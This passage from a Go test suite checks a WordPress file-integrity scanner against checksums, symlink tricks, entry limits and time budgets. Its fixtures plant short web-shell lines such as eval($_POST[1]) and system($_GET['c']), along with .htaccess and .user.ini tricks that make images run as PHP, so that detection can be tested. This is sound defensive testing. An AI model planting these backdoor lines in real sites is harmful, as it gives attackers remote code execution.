	img := filepath.Join(f.home, "public_html/wp-content/uploads/2026/img.jpg")
	for _, l := range []string{"public_html/wp-includes/class-x.php", "public_html/wp-content/plugins/akismet/loader.php", "public_html/x.php"} {
		if err := os.Symlink(img, filepath.Join(f.home, l)); err != nil {
			t.Fatal(err)
		}
	}
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []struct{ kind, sub string }{
		{"core_extra_php", "wp-includes/class-x.php (a symlink to"},
		{"plugin_extra_php", "loader.php (a symlink to"},
		{"core_root_extra_php", "x.php (a symlink to"},
	} {
		if !hasChecksumFinding(r, want.kind, want.sub) {
			t.Errorf("missing %s ~ %q: %+v", want.kind, want.sub, r.Findings)
		}
	}
}

func TestChecksums_WordfenceLoaderOnlyAtCoreRoot(t *testing.T) {
	f, src := checksumFixture(t)
	wf := "<?php\nif (file_exists(__DIR__.'/wp-content/plugins/wordfence/waf/bootstrap.php')) {\n" +
		"\tinclude_once __DIR__.'/wp-content/plugins/wordfence/waf/bootstrap.php';\n}"
	f.write("public_html/wp-content/plugins/akismet/wordfence-waf.php", wf)
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if ak := r.Installs[0].Plugins[0]; ak.ExtraPHPCount != 1 || len(ak.ExtraKnown) != 0 {
		t.Fatalf("a loader inside a plugin was trusted: %+v", ak.SetCheck)
	}
}

func TestChecksums_LocaleFallbackVersionFile(t *testing.T) {
	f, src := checksumFixture(t)
	// de_DE has no set of its own here: en_US stands in, and the build's
	// version.php is en_US's plus its $wp_local_package line.
	en := "<?php\n$wp_version = '6.5.2';\n"
	sums := src.core["6.5.2_el"]
	sums["wp-includes/version.php"] = []string{md5hex(en)}
	src.core = map[string]map[string][]string{"6.5.2_en_US": sums}
	f.write("public_html/wp-includes/version.php", en+"\n$wp_local_package = 'de_DE';\n")
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme", NoPlugins: true})
	if err != nil {
		t.Fatal(err)
	}
	if c := r.Installs[0].Core; c.ModifiedCount != 0 || !strings.Contains(c.Source, "no de_DE checksums") {
		t.Fatalf("core = %+v", c)
	}
	// Anything more in it is a change.
	f.write("public_html/wp-includes/version.php", en+"eval($_POST[1]);\n$wp_local_package = 'de_DE';\n")
	if r, err = s.Checksums(context.Background(), ChecksumOptions{User: "acme", NoPlugins: true}); err != nil {
		t.Fatal(err)
	}
	if !hasChecksumFinding(r, "core_modified", "version.php") {
		t.Errorf("findings: %+v", r.Findings)
	}
}

func TestChecksums_SymlinkedInstallNamed(t *testing.T) {
	f, src := checksumFixture(t)
	if err := os.Symlink(filepath.Join(f.home, "public_html"), filepath.Join(f.home, "site")); err != nil {
		t.Fatal(err)
	}
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	_, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme", Install: "site"})
	if !errors.Is(err, ErrNoInstall) || !strings.Contains(err.Error(), "not followed") {
		t.Fatalf("err = %v", err)
	}
}

func TestWPOrgSource_PluginKnownAndPrune(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Query().Get("request[slug]") {
		case "akismet":
			w.Write([]byte(`{"name":"Akismet","slug":"akismet","version":"5.7.2"}`))
		default:
			w.WriteHeader(http.StatusNotFound)
			w.Write([]byte(`{"error":"Plugin not found."}`))
		}
	}))
	defer srv.Close()
	dir := t.TempDir()
	stale := filepath.Join(dir, "plugins", "old", "1.0.json")
	if err := os.MkdirAll(filepath.Dir(stale), 0o700); err != nil {
		t.Fatal(err)
	}
	os.WriteFile(stale, []byte(`{}`), 0o600)
	long := time.Now().Add(-200 * 24 * time.Hour)
	os.Chtimes(stale, long, long)

	s := &WPOrgSource{CacheDir: dir, InfoURL: srv.URL + "/info/"}
	ctx := context.Background()
	if ok, err := s.PluginKnown(ctx, "akismet"); err != nil || !ok {
		t.Fatalf("akismet: %v %v", ok, err)
	}
	if ok, err := s.PluginKnown(ctx, "premium-thing"); err != nil || ok {
		t.Fatalf("premium: %v %v", ok, err)
	}
	if _, err := os.Stat(stale); !os.IsNotExist(err) {
		t.Errorf("a 200-day-old cache file was kept: %v", err)
	}
	if _, err := os.Stat(filepath.Dir(stale)); !os.IsNotExist(err) {
		t.Errorf("an emptied cache directory was kept: %v", err)
	}
	if _, err := os.Stat(filepath.Join(dir, "plugins", "akismet", "_known.json")); err != nil {
		t.Errorf("known not cached: %v", err)
	}
}

func severityOf(r *ChecksumReport, kind string) string {
	for _, fd := range r.Findings {
		if fd.Kind == kind {
			return fd.Severity
		}
	}
	return ""
}

func TestChecksums_NoReadableVersionOnAKnownSlug(t *testing.T) {
	for _, header := range []string{
		"<?php\n/*\nPlugin Name: Akismet\nVersion: v5.3\n*/",
		"<?php\n/*\nPlugin Name: Akismet\n*/",
		"<?php // header removed",
	} {
		f, src := checksumFixture(t)
		ks := &knownSource{fakeSource: src, known: map[string]bool{"akismet": true}}
		f.write("public_html/wp-content/plugins/akismet/akismet.php", header)
		s := f.scanner(os.Getuid())
		s.ChecksumSource = ks
		r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
		if err != nil {
			t.Fatal(err)
		}
		if severityOf(r, "plugin_unknown_version") != "medium" || !hasChecksumFinding(r, "plugin_unknown_version", "no readable Version header") {
			t.Errorf("%q: findings: %+v", header, r.Findings)
		}
	}
}

func TestChecksums_KnownErrorIsSaid(t *testing.T) {
	f, src := checksumFixture(t)
	ks := &errKnownSource{fakeSource: src}
	f.write("public_html/wp-content/plugins/akismet/akismet.php", "<?php\n/*\nPlugin Name: Akismet\nVersion: 5.3.99\n*/")
	s := f.scanner(os.Getuid())
	s.ChecksumSource = ks
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	ak := r.Installs[0].Plugins[0]
	if !strings.Contains(ak.Unverified, "whether it is a wordpress.org plugin is not known") {
		t.Fatalf("akismet: %q", ak.Unverified)
	}
	// A transport failure stops the rest of the check asking the source.
	if ks.calls != 1 {
		t.Errorf("PluginKnown called %d times after the source went down", ks.calls)
	}
}

type errKnownSource struct {
	*fakeSource
	calls int
}

func (k *errKnownSource) PluginKnown(context.Context, string) (bool, error) {
	k.calls++
	return false, &url.Error{Op: "Get", URL: "https://api.wordpress.org/", Err: errors.New("connection refused")}
}

func TestChecksums_SymlinkedTrees(t *testing.T) {
	link := func(f *fixture, rel string) {
		t.Helper()
		p := filepath.Join(f.home, rel)
		hid := filepath.Join(f.home, ".hid", filepath.Base(rel)+"-real")
		if err := os.MkdirAll(filepath.Dir(hid), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.Rename(p, hid); err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink(hid, p); err != nil {
			t.Fatal(err)
		}
	}
	// A symlinked wp-includes: the install is still found, and medium.
	f, src := checksumFixture(t)
	link(f, "public_html/wp-includes")
	f.write("public_html/wp-load.php", "<?php // load")
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if len(r.Installs) != 1 || severityOf(r, "core_tree_not_compared") != "medium" {
		t.Fatalf("installs %d, findings: %+v", len(r.Installs), r.Findings)
	}
	if _, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme", Install: "public_html"}); err != nil {
		t.Fatalf("named: %v", err)
	}

	// A symlinked wp-admin: the rest is compared, the tree is medium.
	f, src = checksumFixture(t)
	link(f, "public_html/wp-admin")
	s = f.scanner(os.Getuid())
	s.ChecksumSource = src
	if r, err = s.Checksums(context.Background(), ChecksumOptions{User: "acme"}); err != nil {
		t.Fatal(err)
	}
	if c := r.Installs[0].Core; c.Source == "" || len(c.TreesNotCompared) != 1 || !hasChecksumFinding(r, "core_tree_not_compared", "wp-admin") {
		t.Fatalf("core %+v, findings: %+v", c, r.Findings)
	}

	// A symlinked plugin directory named after a wordpress.org plugin.
	f, src = checksumFixture(t)
	link(f, "public_html/wp-content/plugins/akismet")
	link(f, "public_html/wp-content/plugins/premium")
	s = f.scanner(os.Getuid())
	s.ChecksumSource = &knownSource{fakeSource: src, known: map[string]bool{"akismet": true}}
	if r, err = s.Checksums(context.Background(), ChecksumOptions{User: "acme"}); err != nil {
		t.Fatal(err)
	}
	if severityOf(r, "plugin_not_compared") != "medium" || !hasChecksumFinding(r, "plugin_not_compared", "akismet") || hasChecksumFinding(r, "plugin_not_compared", "premium") {
		t.Fatalf("findings: %+v", r.Findings)
	}
}

func TestChecksums_EntryCrowdDoesNotSkipTheCheck(t *testing.T) {
	f, src := checksumFixture(t)
	// Sorted after public_html: discovery finds the install, then runs
	// out of entries.
	for i := 0; i < 300; i++ {
		f.write(fmt.Sprintf("zjunk/%03d", i), "x")
	}
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	s.MaxEntries = 250
	// Named: no discovery walk at all.
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme", Install: "public_html"})
	if err != nil {
		t.Fatal(err)
	}
	if c := r.Installs[0].Core; c.Source == "" || !c.complete || r.Truncated {
		t.Fatalf("named install: core %+v, truncated %v %s", c, r.Truncated, r.TruncatedReason)
	}
	// Discovered: the check counts its own entries.
	if r, err = s.Checksums(context.Background(), ChecksumOptions{User: "acme"}); err != nil {
		t.Fatal(err)
	}
	if len(r.Installs) != 1 || r.Installs[0].Core.Source == "" || !r.Installs[0].Core.complete {
		t.Fatalf("discovered install: %+v", r.Installs)
	}
	if severityOf(r, "discovery_incomplete") != "medium" {
		t.Fatalf("findings: %+v", r.Findings)
	}
	// A crowd inside the core tree: an unfinished compare is medium.
	for i := 0; i < 300; i++ {
		f.write(fmt.Sprintf("public_html/wp-includes/js/x%03d.js", i), "x")
	}
	if r, err = s.Checksums(context.Background(), ChecksumOptions{User: "acme", Install: "public_html"}); err != nil {
		t.Fatal(err)
	}
	if severityOf(r, "check_incomplete") != "medium" {
		t.Fatalf("findings: %+v", r.Findings)
	}
}

func TestChecksums_PluginCapCountsFetches(t *testing.T) {
	f, src := checksumFixture(t)
	// Empty directories sort first and cost nothing.
	for i := 0; i < maxPluginsPerInstall+20; i++ {
		if err := os.MkdirAll(filepath.Join(f.home, fmt.Sprintf("public_html/wp-content/plugins/0%03d", i)), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	var ak *PluginCheck
	for _, pc := range r.Installs[0].Plugins {
		if pc.Slug == "akismet" {
			ak = pc
		}
	}
	if ak == nil || ak.Source == "" || hasChecksumFinding(r, "plugins_over_cap", "") {
		t.Fatalf("akismet %+v, findings: %+v", ak, r.Findings)
	}
	// Plugins that each cost a fetch: the ones over the cap are listed.
	for i := 0; i < maxPluginsPerInstall; i++ {
		f.write(fmt.Sprintf("public_html/wp-content/plugins/a%03d/a%03d.php", i, i), "<?php\n/* Plugin Name: A\n * Version: 1.0 */")
	}
	if r, err = s.Checksums(context.Background(), ChecksumOptions{User: "acme"}); err != nil {
		t.Fatal(err)
	}
	if severityOf(r, "plugins_over_cap") != "medium" || !slices.Contains(r.Installs[0].PluginsUnverified, "akismet") {
		t.Fatalf("findings: %+v", r.Findings)
	}
}

func TestChecksums_WordfenceLoaderNeedsItsPlugin(t *testing.T) {
	f, src := checksumFixture(t)
	wf := func(dir string) string {
		return "<?php\nif (file_exists(__DIR__.'/" + dir + "/plugins/wordfence/waf/bootstrap.php')) {\n" +
			"\tinclude_once __DIR__.'/" + dir + "/plugins/wordfence/waf/bootstrap.php';\n}"
	}
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	// Its plugin absent (or its bootstrap planted in a headerless dir).
	f.write("public_html/wordfence-waf.php", wf("wp-content"))
	f.write("public_html/wp-content/plugins/wordfence/waf/bootstrap.php", "<?php eval($_POST[1]);")
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if c := r.Installs[0].Core; len(c.ExtraKnown) != 0 || c.ExtraPHPRootCount != 1 || !hasChecksumFinding(r, "core_root_extra_php", "") {
		t.Fatalf("core %+v", c)
	}
	// Another directory than wp-content is never known.
	f.write("public_html/wordfence-waf.php", wf("cache"))
	if r, err = s.Checksums(context.Background(), ChecksumOptions{User: "acme"}); err != nil {
		t.Fatal(err)
	}
	if c := r.Installs[0].Core; len(c.ExtraKnown) != 0 || c.ExtraPHPRootCount != 1 {
		t.Fatalf("core %+v", c)
	}
}

func TestChecksums_PluginCutShortIsMedium(t *testing.T) {
	f, src := checksumFixture(t)
	// A plugin sorted first, with a crowd of files: akismet is not reached.
	f.write("public_html/wp-content/plugins/aaa/aaa.php", "<?php\n/* Plugin Name: A\n * Version: 1.0 */")
	for i := 0; i < 400; i++ {
		f.write(fmt.Sprintf("public_html/wp-content/plugins/aaa/d/%03d.txt", i), "x")
	}
	src.plugins["aaa/1.0"] = map[string][]string{"aaa.php": {md5hex("<?php\n/* Plugin Name: A\n * Version: 1.0 */")}}
	f.write("public_html/wp-content/plugins/akismet/class.akismet.php", "<?php // class\n@eval($_COOKIE['k']);")
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	s.MaxEntries = 300
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme", Install: "public_html"})
	if err != nil {
		t.Fatal(err)
	}
	if severityOf(r, "check_incomplete") != "medium" || !hasChecksumFinding(r, "check_incomplete", "plugin akismet") || !hasChecksumFinding(r, "check_incomplete", "entry limit") {
		t.Fatalf("findings: %+v", r.Findings)
	}
}

func TestChecksums_SymlinkedVersionFile(t *testing.T) {
	f, src := checksumFixture(t)
	p := filepath.Join(f.home, "public_html/wp-includes/version.php")
	hid := filepath.Join(f.home, ".v.php")
	if err := os.Rename(p, hid); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(hid, p); err != nil {
		t.Fatal(err)
	}
	f.write("public_html/wp-load.php", "<?php // load")
	f.write("public_html/wp-includes/class-x.php", "<?php eval($_POST[1]);")
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	for _, in := range []string{"", "public_html"} {
		r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme", Install: in})
		if err != nil {
			t.Fatalf("%q: %v", in, err)
		}
		if len(r.Installs) != 1 || severityOf(r, "core_unknown_release") != "medium" || !hasChecksumFinding(r, "core_unknown_release", "version.php is a symlink") {
			t.Fatalf("%q: installs %d, findings: %+v", in, len(r.Installs), r.Findings)
		}
	}
}

func TestChecksums_WordfenceLoaderWithoutPlugins(t *testing.T) {
	f, src := checksumFixture(t)
	f.write("public_html/wordfence-waf.php", "<?php\nif (file_exists(__DIR__.'/wp-content/plugins/wordfence/waf/bootstrap.php')) {\n"+
		"\tinclude_once __DIR__.'/wp-content/plugins/wordfence/waf/bootstrap.php';\n}")
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme", NoPlugins: true})
	if err != nil {
		t.Fatal(err)
	}
	if c := r.Installs[0].Core; c.ExtraPHPRootCount != 0 || !hasChecksumFinding(r, "core_extra_known", "plugins=false") {
		t.Fatalf("core %+v, findings: %+v", c, r.Findings)
	}
}

func TestChecksums_SymlinkLookupsAreCapped(t *testing.T) {
	f, src := checksumFixture(t)
	for i := 0; i < maxPluginsPerInstall+10; i++ {
		if err := os.Symlink("/tmp", filepath.Join(f.home, fmt.Sprintf("public_html/wp-content/plugins/l%03d", i))); err != nil {
			t.Fatal(err)
		}
	}
	ks := &countingKnown{fakeSource: src}
	s := f.scanner(os.Getuid())
	s.ChecksumSource = ks
	if _, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"}); err != nil {
		t.Fatal(err)
	}
	if ks.calls > maxPluginsPerInstall {
		t.Fatalf("%d lookups", ks.calls)
	}
}

type countingKnown struct {
	*fakeSource
	calls int
}

func (k *countingKnown) PluginKnown(context.Context, string) (bool, error) {
	k.calls++
	return false, nil
}

// slowSource waits out its context for the named slug ("" = core).
type slowSource struct {
	*fakeSource
	slow string
}

func (s *slowSource) Core(ctx context.Context, v, l string) (map[string][]string, error) {
	if s.slow == "" {
		<-ctx.Done()
		return nil, ctx.Err()
	}
	return s.fakeSource.Core(ctx, v, l)
}

func (s *slowSource) Plugin(ctx context.Context, slug, v string) (map[string][]string, error) {
	if slug == s.slow {
		<-ctx.Done()
		return nil, ctx.Err()
	}
	return s.fakeSource.Plugin(ctx, slug, v)
}

func TestChecksums_FetchCutByTheBudgetIsMedium(t *testing.T) {
	for _, slow := range []string{"", "akismet"} {
		f, src := checksumFixture(t)
		s := f.scanner(os.Getuid())
		s.ChecksumSource = &slowSource{fakeSource: src, slow: slow}
		s.ChecksumBudget = 300 * time.Millisecond
		r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme", Install: "public_html"})
		if err != nil {
			t.Fatal(err)
		}
		want := ": core"
		if slow != "" {
			want = "plugin akismet"
		}
		if severityOf(r, "check_incomplete") != "medium" || !hasChecksumFinding(r, "check_incomplete", want) || !hasChecksumFinding(r, "check_incomplete", "time budget spent") {
			t.Errorf("slow %q: findings: %+v", slow, r.Findings)
		}
		if slow == "" && !hasChecksumFinding(r, "check_incomplete", "its plugins") {
			t.Errorf("plugins after a cut core: %+v", r.Findings)
		}
	}
}

func TestChecksums_SymlinkPastTheCapIsMedium(t *testing.T) {
	f, src := checksumFixture(t)
	for _, d := range []string{"akismet", "premium"} {
		if err := os.RemoveAll(filepath.Join(f.home, "public_html/wp-content/plugins", d)); err != nil {
			t.Fatal(err)
		}
	}
	for i := 0; i < maxPluginsPerInstall; i++ {
		if err := os.Symlink("/tmp", filepath.Join(f.home, fmt.Sprintf("public_html/wp-content/plugins/a%03d", i))); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.Symlink("/tmp", filepath.Join(f.home, "public_html/wp-content/plugins/akismet")); err != nil {
		t.Fatal(err)
	}
	s := f.scanner(os.Getuid())
	s.ChecksumSource = &knownSource{fakeSource: src, known: map[string]bool{"akismet": true}}
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if severityOf(r, "plugins_over_cap") != "medium" {
		t.Fatalf("findings: %+v", r.Findings)
	}
}

func TestChecksums_CheckReasonIsTheChecks(t *testing.T) {
	w := &walker{rep: &Report{}}
	w.truncate("time budget spent (discovery)")
	mark := len(w.cuts)
	w.truncate("time budget spent")
	if got := strings.Join(w.cuts[mark:], "; "); got != "time budget spent" {
		t.Fatalf("check reason = %q (report: %q)", got, w.rep.TruncatedReason)
	}
}

func TestScan_FindsAnInstallWithASymlinkedVersionFile(t *testing.T) {
	f, _ := checksumFixture(t)
	p := filepath.Join(f.home, "public_html/wp-includes/version.php")
	if err := os.Rename(p, filepath.Join(f.home, ".v.php")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(filepath.Join(f.home, ".v.php"), p); err != nil {
		t.Fatal(err)
	}
	f.write("public_html/wp-load.php", "<?php // load")
	r, err := f.scanner(os.Getuid()).Scan(context.Background(), Options{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if len(r.Installs) != 1 || r.Installs[0].WPVersion != "" {
		t.Fatalf("installs: %+v", r.Installs)
	}
}

func relink(t *testing.T, f *fixture, rel string) {
	t.Helper()
	p := filepath.Join(f.home, rel)
	hid := filepath.Join(f.home, ".hid", strings.ReplaceAll(rel, "/", "_"))
	if err := os.MkdirAll(filepath.Dir(hid), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Rename(p, hid); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(hid, p); err != nil {
		t.Fatal(err)
	}
}

func TestChecksums_SymlinkedSubdirectoryHidesCode(t *testing.T) {
	f, src := checksumFixture(t)
	f.write("public_html/wp-content/plugins/akismet/_inc/a.js", "/* a */")
	src.plugins["akismet/5.3"]["_inc/a.js"] = []string{md5hex("/* a */")}
	relink(t, f, "public_html/wp-includes/js")
	relink(t, f, "public_html/wp-content/plugins/akismet/_inc")
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if severityOf(r, "core_hidden") != "medium" || !hasChecksumFinding(r, "core_hidden", "wp-includes/js/jquery.min.js under wp-includes/js (a symlink") ||
		severityOf(r, "plugin_hidden") != "medium" || !hasChecksumFinding(r, "plugin_hidden", "_inc/a.js") {
		t.Fatalf("findings: %+v", r.Findings)
	}
	// An absent release file in a directory that was listed stays info.
	if c := r.Installs[0].Core; c.Missing != 1 || c.HiddenCount != 1 {
		t.Fatalf("core missing %d hidden %d", c.Missing, c.HiddenCount)
	}
}

func TestChecksums_SymlinkedPluginsDir(t *testing.T) {
	for _, d := range []string{"public_html/wp-content/plugins", "public_html/wp-content"} {
		f, src := checksumFixture(t)
		relink(t, f, d)
		s := f.scanner(os.Getuid())
		s.ChecksumSource = src
		r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
		if err != nil {
			t.Fatal(err)
		}
		if severityOf(r, "plugins_dir_not_compared") != "medium" {
			t.Errorf("%s: findings: %+v", d, r.Findings)
		}
	}
}

func TestChecksums_SymlinkedMainFile(t *testing.T) {
	f, src := checksumFixture(t)
	relink(t, f, "public_html/wp-content/plugins/akismet/akismet.php")
	if err := os.Remove(filepath.Join(f.home, "public_html/wp-content/plugins/akismet/class.akismet.php")); err != nil {
		t.Fatal(err)
	}
	s := f.scanner(os.Getuid())
	s.ChecksumSource = &knownSource{fakeSource: src, known: map[string]bool{"akismet": true}}
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if severityOf(r, "plugin_unknown_version") != "medium" || !hasChecksumFinding(r, "plugin_unknown_version", "akismet.php is a symlink") {
		t.Fatalf("findings: %+v", r.Findings)
	}
}

// Wherever the entry limit stops the check, a modified plugin file never
// leaves the report at info only.
func TestChecksums_NoStopPointLeavesInfoOnly(t *testing.T) {
	f, src := checksumFixture(t)
	f.write("public_html/wp-content/plugins/akismet/class.akismet.php", "<?php // class\n@eval($_COOKIE['k']);")
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	for max := 1; max <= 40; max++ {
		s.MaxEntries = max
		r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme", Install: "public_html"})
		if err != nil {
			t.Fatal(err)
		}
		worst := "info"
		for _, fd := range r.Findings {
			if fd.Severity != "info" {
				worst = fd.Severity
			}
		}
		if worst == "info" {
			t.Fatalf("MaxEntries %d: only info: %+v", max, r.Findings)
		}
	}
}

func TestChecksums_CancelIsNotAnUnreachableSource(t *testing.T) {
	f, src := checksumFixture(t)
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(ctx, ChecksumOptions{User: "acme", Install: "public_html"})
	if err != nil {
		t.Fatal(err)
	}
	for _, fd := range r.Findings {
		if strings.Contains(fd.Detail, "unreachable") {
			t.Errorf("%+v", fd)
		}
	}
	if severityOf(r, "check_incomplete") != "medium" {
		t.Fatalf("findings: %+v", r.Findings)
	}
}

func TestChecksums_SymlinkedSingleFilePluginIsNotLookedUp(t *testing.T) {
	f, src := checksumFixture(t)
	ks := &countingKnown{fakeSource: src}
	s := f.scanner(os.Getuid())
	s.ChecksumSource = ks
	if _, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"}); err != nil {
		t.Fatal(err)
	}
	base := ks.calls // the premium plugin's lookup
	if err := os.Symlink("/tmp/x.php", filepath.Join(f.home, "public_html/wp-content/plugins/one.php")); err != nil {
		t.Fatal(err)
	}
	ks.calls = 0
	if _, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"}); err != nil {
		t.Fatal(err)
	}
	if ks.calls != base {
		t.Fatalf("%d lookups, %d without the symlink", ks.calls, base)
	}
}

func runChecks(t *testing.T, f *fixture, src ChecksumSource, opt ChecksumOptions) *ChecksumReport {
	t.Helper()
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	opt.User = "acme"
	r, err := s.Checksums(context.Background(), opt)
	if err != nil {
		t.Fatal(err)
	}
	return r
}

func TestChecksums_DirectoryWhereTheReleaseHasAFile(t *testing.T) {
	f, src := checksumFixture(t)
	if err := os.Remove(filepath.Join(f.home, "public_html/wp-login.php")); err != nil {
		t.Fatal(err)
	}
	f.write("public_html/wp-login.php/index.php", "<?php system($_GET['c']);")
	r := runChecks(t, f, src, ChecksumOptions{NoPlugins: true})
	if severityOf(r, "core_modified") != "high" || !hasChecksumFinding(r, "core_modified", "wp-login.php (a directory where the release has a file)") {
		t.Fatalf("findings: %+v", r.Findings)
	}
}

func TestChecksums_CoreTreeFilesThatCanRun(t *testing.T) {
	f, src := checksumFixture(t)
	f.write("public_html/wp-includes/.user.ini", "auto_prepend_file=/home/acme/x")
	f.write("public_html/wp-admin/.htaccess", "AddHandler application/x-httpd-php .png")
	f.write("public_html/wp-includes/css/a.php.png", "<?php eval($_POST[1]);")
	if err := os.Symlink("/home/acme/x", filepath.Join(f.home, "public_html/wp-admin/notes.txt")); err != nil {
		t.Fatal(err)
	}
	r := runChecks(t, f, src, ChecksumOptions{NoPlugins: true})
	if severityOf(r, "core_extra_config") != "medium" || !hasChecksumFinding(r, "core_extra_config", "wp-includes/.user.ini") || !hasChecksumFinding(r, "core_extra_config", "wp-admin/.htaccess") {
		t.Fatalf("config: %+v", r.Findings)
	}
	c := r.Installs[0].Core
	if c.ExtraPHPCount != 2 || !contains(c.ExtraPHP, "wp-includes/css/a.php.png") || severityOf(r, "core_extra_php") != "high" {
		t.Fatalf("extra: %+v", c.ExtraPHP)
	}
	if !strings.Contains(strings.Join(c.ExtraPHP, " "), `wp-admin/notes.txt (a symlink to "/home/acme/x")`) {
		t.Fatalf("symlink: %+v", c.ExtraPHP)
	}
}

func TestChecksums_KnownPluginWithNoRootPHP(t *testing.T) {
	f, src := checksumFixture(t)
	dir := filepath.Join(f.home, "public_html/wp-content/plugins/akismet")
	if err := os.Rename(filepath.Join(dir, "akismet.php"), filepath.Join(dir, "akismet.txt")); err != nil {
		t.Fatal(err)
	}
	if err := os.Remove(filepath.Join(dir, "class.akismet.php")); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(f.home, "public_html/wp-content/plugins/emptyone"), 0o755); err != nil {
		t.Fatal(err)
	}
	r := runChecks(t, f, &knownSource{fakeSource: src, known: map[string]bool{"akismet": true, "emptyone": true}}, ChecksumOptions{})
	if severityOf(r, "plugin_unknown_version") != "medium" || !hasChecksumFinding(r, "plugin_unknown_version", "akismet: a wordpress.org plugin, but no PHP file at its root") {
		t.Fatalf("findings: %+v", r.Findings)
	}
	if hasChecksumFinding(r, "plugin_unknown_version", "emptyone") {
		t.Fatalf("an empty directory is a finding: %+v", r.Findings)
	}
}

// themeFixture adds a bundled theme to the core set.
func themeFixture(t *testing.T) (*fixture, *fakeSource) {
	f, src := checksumFixture(t)
	for rel, body := range map[string]string{
		"style.css":         "/* Theme Name: Twenty Twenty-Four\nVersion: 1.1 */",
		"functions.php":     "<?php // theme",
		"patterns/page.php": "<?php // pattern",
		"assets/css/x.css":  "a{}",
	} {
		f.write("public_html/wp-content/themes/twentytwentyfour/"+rel, body)
		src.core["6.5.2_el"]["wp-content/themes/twentytwentyfour/"+rel] = []string{md5hex(body)}
	}
	// A bundled theme the site removed: nothing to say.
	src.core["6.5.2_el"]["wp-content/themes/twentytwentythree/style.css"] = []string{md5hex("x")}
	return f, src
}

func TestChecksums_BundledTheme(t *testing.T) {
	f, src := themeFixture(t)
	r := runChecks(t, f, src, ChecksumOptions{NoPlugins: true})
	if th := r.Installs[0].Themes; len(th) != 1 || th[0].Name != "twentytwentyfour" || th[0].Unverified != "" || th[0].Checked != 4 || th[0].Missing != 0 {
		t.Fatalf("themes: %+v", th)
	}
	for _, fd := range r.Findings {
		if fd.Severity != "info" {
			t.Errorf("a clean theme has a %s finding: %+v", fd.Severity, fd)
		}
	}

	f.write("public_html/wp-content/themes/twentytwentyfour/functions.php", "<?php // theme\neval($_POST[1]);")
	f.write("public_html/wp-content/themes/twentytwentyfour/patterns/x.php", "<?php system($_GET['c']);")
	r = runChecks(t, f, src, ChecksumOptions{NoPlugins: true})
	if severityOf(r, "theme_modified") != "high" || severityOf(r, "theme_extra_php") != "high" {
		t.Fatalf("findings: %+v", r.Findings)
	}
}

func TestChecksums_UpdatedOrHiddenTheme(t *testing.T) {
	f, src := themeFixture(t)
	f.write("public_html/wp-content/themes/twentytwentyfour/style.css", "/* Theme Name: Twenty Twenty-Four\nVersion: 1.2 */")
	r := runChecks(t, f, src, ChecksumOptions{NoPlugins: true})
	if severityOf(r, "themes_unverified") != "info" || severityOf(r, "theme_modified") != "" {
		t.Fatalf("updated: %+v", r.Findings)
	}

	f, src = themeFixture(t)
	relink(t, f, "public_html/wp-content/themes/twentytwentyfour")
	r = runChecks(t, f, src, ChecksumOptions{NoPlugins: true})
	if severityOf(r, "theme_not_compared") != "medium" {
		t.Fatalf("symlinked: %+v", r.Findings)
	}
}

func TestScan_FindsAnInstallWithEveryMarkerSymlinked(t *testing.T) {
	f, _ := checksumFixture(t)
	f.write("public_html/wp-load.php", "<?php // load")
